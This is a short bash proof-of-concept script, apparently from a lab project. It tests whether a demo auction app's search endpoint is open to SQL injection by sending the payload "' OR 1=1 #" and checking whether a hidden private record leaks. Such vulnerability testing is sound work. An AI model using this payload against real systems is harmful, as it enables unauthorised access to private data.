#!/usr/bin/env bash
# PoC #1 — SQL Injection in auction search (GET /auctions?q=)
# Succeeds on the vulnerable edition, fails on the secure edition.
# Read-only: changes no data. No restore needed.
set -u
BASE_URL="${BASE_URL:-http://127.0.0.1:5000}"
MARKER="PRIVATE_DEMO_01"
PAYLOAD="' OR 1=1 #"

echo "== PoC #1 SQL Injection =="
echo "Target: $BASE_URL/auctions"

baseline="$(curl -s "$BASE_URL/auctions")"
if echo "$baseline" | grep -q "$MARKER"; then
  echo "SETUP ERROR: the private record is already visible without injection."
  exit 2
fi
echo "[1] Baseline search: private record '$MARKER' is NOT listed (as expected)."

echo "[2] Sending crafted search: q=$PAYLOAD"
injected="$(curl -s -G "$BASE_URL/auctions" --data-urlencode "q=$PAYLOAD")"

if echo "$injected" | grep -q "$MARKER"; then
  echo "RESULT: VULNERABLE — the injection bypassed is_public and exposed '$MARKER'."
  exit 0
else
  echo "RESULT: NOT VULNERABLE — the private record stayed hidden (secure edition)."
  exit 1
fi
